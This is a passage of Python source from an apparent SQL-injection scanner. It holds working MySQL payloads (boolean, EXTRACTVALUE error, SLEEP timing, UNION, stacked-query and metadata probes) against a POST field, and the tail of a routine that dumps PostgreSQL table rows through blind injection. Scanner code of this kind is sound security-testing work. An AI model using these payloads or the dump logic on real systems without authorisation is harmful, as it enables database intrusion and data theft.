            raise ValueError("PostgreSQL dump request budget exhausted.")
        used[0] += 1
        return request(candidate_url)

    def report(value: str, repetition: int, observation: ScannerObservation,
               oracle_class: str = "UNKNOWN_CLASS") -> None:
        if probe_callback is None:
            return
        outcome, reason, _ = _probe_characteristics(observation, value)
        probe_callback({
            "phase": "probe", "technique": "dump", "repetition": repetition,
            "status": observation.status_code, "duration_ms": observation.duration_ms,
            "response_bytes": observation.response_bytes, "outcome": outcome,
            "failure_reason": reason[:240], "oracle_class": oracle_class,
        })

    predicate, scalar = _generic_boolean_scalar_extractor(
        url, parameter, selected, context, bounded_request, report, baseline,
        boolean_true_suffix, boolean_false_suffix, request_budget=budget,
    )

    rows: list[tuple[str, ...]] = []
    for offset in range(max_rows):
        marker_expr = (
            "(SELECT 'R' FROM " + POSTGRESQL_ADAPTER.quote_identifier(schema_name)
            + "." + POSTGRESQL_ADAPTER.quote_identifier(table_name)
            + " ORDER BY ctid LIMIT 1 OFFSET " + str(offset) + ")"
        )
        marker_a = scalar(marker_expr, 1, "LENGTH", "SUBSTRING")
        marker_b = scalar(marker_expr, 1, "LENGTH", "SUBSTRING")
        if marker_a != marker_b:
            raise ValueError("PostgreSQL dump row-presence check was not repeatable.")
        if marker_a == "":
            break
        if marker_a != "R":
            raise ValueError("PostgreSQL dump returned an invalid row-presence marker.")

        row: list[str] = []
        for column in columns:
            expression = POSTGRESQL_ADAPTER.dump_cell_expression(
                schema_name, table_name, column, offset
            )
            first = scalar(expression, 1024, "LENGTH", "SUBSTRING")
            second = scalar(expression, 1024, "LENGTH", "SUBSTRING")
            if first != second:
                raise ValueError("PostgreSQL dump cell was not repeatable; no result was accepted.")
            if first == "N":
                row.append("[NULL]")
            elif first.startswith("V") and re.fullmatch(r"(?:[0-9a-fA-F]{2})*", first[1:]):
                try:
                    row.append(bytes.fromhex(first[1:]).decode("utf-8"))
                except UnicodeDecodeError as exc:
                    raise ValueError("PostgreSQL text cell was not valid UTF-8.") from exc
            elif first.startswith("B") and re.fullmatch(r"(?:[0-9a-fA-F]{2})*", first[1:]):
                row.append("0x" + first[1:].upper())
            else:
                raise ValueError("PostgreSQL dump returned malformed cell metadata.")
        rows.append(tuple(row))
    return tuple(rows)


def assess_post_parameter(
    url: str,
    parameter: str,
    form_pairs: tuple[tuple[str, str], ...],
    original_value: str,
    request: Callable[[str], ScannerObservation],
    *,
    dbms: str | None = "mysql",
    form_page_url: str | None = None,
    payload_callback: Callable[[str, str, int, int], None] | None = None,
) -> SqlAssessmentResult:
    """Assess one URL-encoded POST field using bounded, read-only SQLi checks.

    The request callback receives a URL-encoded body. Every probe changes only
    the selected field; all other synthetic form fields are preserved.
    """
    if not isinstance(form_pairs, tuple) or len(form_pairs) > 256:
        raise ValueError("Unsupported POST form context.")
    context = classify_parameter_context(parameter, original_value)
    if not any(name == parameter for name, _value in form_pairs):
        raise ValueError("Selected POST parameter is absent from the form.")
    vendor = dbms if dbms == "mysql" else None
    events: list[dict] = []
    findings: list[ScannerFinding] = []
    techniques: list[str] = []

    def send(value: str, technique: str, repetition: int) -> ScannerObservation:
        changed = list(form_pairs)
        selected_index = next(i for i, (name, _old) in enumerate(changed) if name == parameter)
        changed[selected_index] = (parameter, value)
        observation = request(urlencode(changed))
        events.append({"technique": technique, "parameter": parameter,
                       "repetition": repetition, "status": observation.status_code})
        if payload_callback is not None:
            payload_callback(technique, value, repetition, observation.status_code)
        return observation

    baseline = send(original_value, "baseline", 0)
    from swarm.engines.scanner.engine import _normalized_response_digest
    base_digest = _normalized_response_digest(baseline, (original_value,))
    base_signals = analyze_sql_error_signals(
        baseline.body.decode("utf-8", errors="replace")
    ).signals
    base_keys = {(item.vendor, item.signature) for item in base_signals}

    # Boolean and inline-expression contexts: repeat both conditions twice.
    pairs = list(_boolean_pairs(context, vendor))
    for pair_name, true_suffix, false_suffix in pairs:
        true_value = original_value + true_suffix
        false_value = original_value + false_suffix
        true_obs: list[ScannerObservation] = []
        false_obs: list[ScannerObservation] = []
        for repetition in (1, 2):
            true_obs.append(send(true_value, "inline" if "inline" in pair_name else "boolean", repetition))
            false_obs.append(send(false_value, "inline" if "inline" in pair_name else "boolean", repetition))
        true_hashes = [_normalized_response_digest(item, (original_value, true_value)) for item in true_obs]
        false_hashes = [_normalized_response_digest(item, (original_value, false_value)) for item in false_obs]
        if (
            all(item.status_code == baseline.status_code for item in (*true_obs, *false_obs))
            and true_hashes[0] == true_hashes[1]
            and false_hashes[0] == false_hashes[1]
            and true_hashes[0] != false_hashes[0]
        ):
            findings.append(_finding(url, parameter, f"MySQL Boolean SQL injection (POST, {context.context})",
                "high", 90, "Repeated true and false predicates produced distinct, internally stable POST responses; the true response need not equal the unauthenticated baseline.",
                {"method":"POST","form_page_url":form_page_url or url,
                     "content_type":"application/x-www-form-urlencoded",
                 "detection":"active_boolean_differential","technique":pair_name,
                 "context":context.context,"baseline_status":baseline.status_code,
                 "true_statuses":[x.status_code for x in true_obs],
                 "false_statuses":[x.status_code for x in false_obs],
                 "baseline_normalized_sha256":base_digest,
                 "true_normalized_sha256":true_hashes,"false_normalized_sha256":false_hashes,
                 "repeatable":True,"payload_values_stored":False}))
            break
    techniques.extend(("boolean", "inline"))

    # MySQL error-based checks: quote errors and a bounded XPath error marker.
    detected_errors: dict[tuple[str, str], object] = {}
    error_statuses: list[int] = []
    error_values = [original_value + "'", original_value + '"']
    if context.context in {"single_quoted_string", "unquoted_token"}:
        error_values.append(original_value + "' AND EXTRACTVALUE(1,CONCAT(0x7e,'SWARM_ERR_7F3A91'))-- ")
    else:
        error_values.append(original_value + " AND EXTRACTVALUE(1,CONCAT(0x7e,'SWARM_ERR_7F3A91'))")
    for error_value in error_values:
        observations = [send(error_value, "error", repetition) for repetition in (1, 2)]
        error_statuses.extend(item.status_code for item in observations)
        signal_maps = [
            {(item.vendor, item.signature): item for item in analyze_sql_error_signals(
                observation.body.decode("utf-8", errors="replace")
            ).signals}
            for observation in observations
        ]
        for key in signal_maps[0].keys() & signal_maps[1].keys():
            if key not in base_keys:
                detected_errors[key] = signal_maps[0][key]
    if detected_errors:
        vendors = sorted({item.vendor for item in detected_errors.values()})
        findings.append(_finding(url, parameter, f"MySQL error-based SQL injection signal ({', '.join(vendors)})",
            "high", 75, "A MySQL-compatible database error signature appeared repeatedly after controlled POST syntax probes and was absent from baseline.",
            {"method":"POST","form_page_url":form_page_url or url,
                     "content_type":"application/x-www-form-urlencoded",
             "detection":"active_error_signal","technique":"mysql_repeatable_error_probe",
             "dbms_signals":[{"vendor":item.vendor,"signature":item.signature} for item in detected_errors.values()],
             "probe_statuses":error_statuses,"repeatable":True,"payload_values_stored":False,
             "confirmation":"candidate_requires_independent_verification"}))
    techniques.append("error")

    # Timing: two paired baseline controls and two short MySQL SLEEP probes.
    controls = [send(original_value, "time_control", n).duration_ms for n in (1, 2)]
    if context.context in {"single_quoted_string", "unquoted_token"}:
        delay_value = original_value + "' AND SLEEP(2)-- "
    else:
        delay_value = original_value + " AND SLEEP(2)"
    delayed = [send(delay_value, "time", n) for n in (1, 2)]
    control_median = statistics.median(controls)
    delta = statistics.median(item.duration_ms for item in delayed) - control_median
    stable_controls = max(controls) - min(controls) <= max(500, round(control_median * 0.5))
    if (
        stable_controls
        and all(item.duration_ms - control_median >= MIN_TIME_DELTA_MS for item in delayed)
        and delta >= MIN_TIME_DELTA_MS
        and all(item.status_code == baseline.status_code for item in delayed)
    ):
        findings.append(_finding(url, parameter, "MySQL time-based blind SQL injection (POST)",
            "high", 85, "Two bounded MySQL delay probes exceeded paired baseline latency by the configured threshold.",
            {"method":"POST","form_page_url":form_page_url or url,
                     "content_type":"application/x-www-form-urlencoded",
             "detection":"active_time_delay","technique":"time_based_blind","dbms":"mysql",
             "baseline_durations_ms":controls,"probe_durations_ms":[x.duration_ms for x in delayed],
             "delta_ms":round(delta),"threshold_ms":MIN_TIME_DELTA_MS,
             "repeatable":True,"payload_values_stored":False}))
    techniques.append("time")

    # UNION probes reflect only a random-looking SWARM marker and NULLs.
    # Suppress the original row before UNION ALL so first-row-only pages
    # render the canary row instead of hiding it behind the original record.
    if context.context in {"single_quoted_string", "unquoted_token"}:
        union_prefix = original_value + "' AND 1=2 UNION ALL SELECT "
    elif context.context == "double_quoted_string":
        union_prefix = original_value + '" AND 1=2 UNION ALL SELECT '
    else:
        union_prefix = original_value + " AND 1=2 UNION ALL SELECT "
    union_count: int | None = None
    marker = _MARKER.encode("ascii")
    for columns in range(1, MAX_UNION_COLUMNS + 1):
        expressions = [f"'{_MARKER}'"] + ["NULL"] * (columns - 1)
        candidate = union_prefix + ",".join(expressions) + "-- "
        observation = send(candidate, "union", columns)
        if (
            marker not in baseline.body
            and observation.status_code == baseline.status_code
            and _union_marker_is_query_result(observation, candidate)
        ):
            confirmation = send(candidate, "union", columns + 10)
            if (
                confirmation.status_code == baseline.status_code
                and _union_marker_is_query_result(confirmation, candidate)
            ):
                union_count = columns
                findings.append(_finding(url, parameter, f"MySQL UNION SQL injection (POST, {columns} columns)",
                    "high", 90, "A unique SWARM marker was reflected twice through a bounded UNION SELECT containing no application table references.",
                    {"method":"POST","form_page_url":form_page_url or url,
                     "content_type":"application/x-www-form-urlencoded",
                     "detection":"active_union_marker","technique":"union_column_probe",
                     "column_count":columns,"marker_reflected":True,
                     "application_data_accessed":False,"payload_values_stored":False}))
                break
    techniques.append("union")

    # Read-only stacked query: a constant SELECT only, never DML/DDL.
    stacked_marker = "SWARM_STACKED_7F3A91"
    if context.context in {"single_quoted_string", "unquoted_token"}:
        stacked_value = original_value + "';SELECT '" + stacked_marker + "'-- "
    else:
        stacked_value = original_value + ";SELECT '" + stacked_marker + "'"
    stacked_observation = send(stacked_value, "stacked", 1)
    if _union_marker_is_query_result(stacked_observation, stacked_value, stacked_marker):
        findings.append(_finding(url, parameter, "MySQL stacked-query execution signal (POST)",
            "high", 85, "A read-only constant SELECT marker was returned after a stacked statement separator; no application table was queried.",
            {"method":"POST","form_page_url":form_page_url or url,
                     "content_type":"application/x-www-form-urlencoded",
             "detection":"mysql_stacked_constant_marker","technique":"stacked_read_only_select",
             "marker_reflected":True,"read_only":True,"payload_values_stored":False}))
    techniques.append("stacked")

    # Metadata-only checks are attempted only after a UNION column count is known.
    if union_count:
        version_expression = "CONCAT('SWARM_VERSION:',VERSION())"
        database_expression = "CONCAT('SWARM_DATABASE_BEGIN:',HEX(DATABASE()),':SWARM_DATABASE_END')"
        for label, expression, repetition in (
            ("version", version_expression, 1),
            ("database", database_expression, 2),
        ):
            expressions = [expression] + ["NULL"] * (union_count - 1)
            submitted = union_prefix + ",".join(expressions) + "-- "
            observations = [send(submitted, "enumeration", repetition + attempt) for attempt in (0, 1)]
            if label == "database":
                values = [_mysql_database_result_value(item, submitted) for item in observations]
            else:
                values = [
                    _mysql_metadata_value(item, "SWARM_VERSION:", submitted)
                    for item in observations
                ]
            if values[0] is not None and values[0] == values[1]:
                value = values[0][:160]
                findings.append(_finding(url, parameter, f"MySQL {label} metadata exposed (POST)",
                    "info", 80, f"The MySQL {label} metadata expression returned a repeatable value; no application rows were queried.",
                    {"method":"POST","form_page_url":form_page_url or url,
                     "content_type":"application/x-www-form-urlencoded",
                     "detection":"dbms_version_metadata" if label == "version" else "dbms_database_metadata",
                     "technique":"version_banner" if label == "version" else "current_database",
                     "dbms":"mysql",
                     "version_banner" if label == "version" else "database_name":value,
                     "metadata_marker":"hex_delimited_result" if label == "database" else "named_result_marker",
                     "payload_values_stored":False}))
    techniques.append("enumeration")

    return SqlAssessmentResult(tuple(findings), "mysql", "preferred" if dbms != "mysql" else "fingerprinted",
                               tuple(techniques), tuple(events))
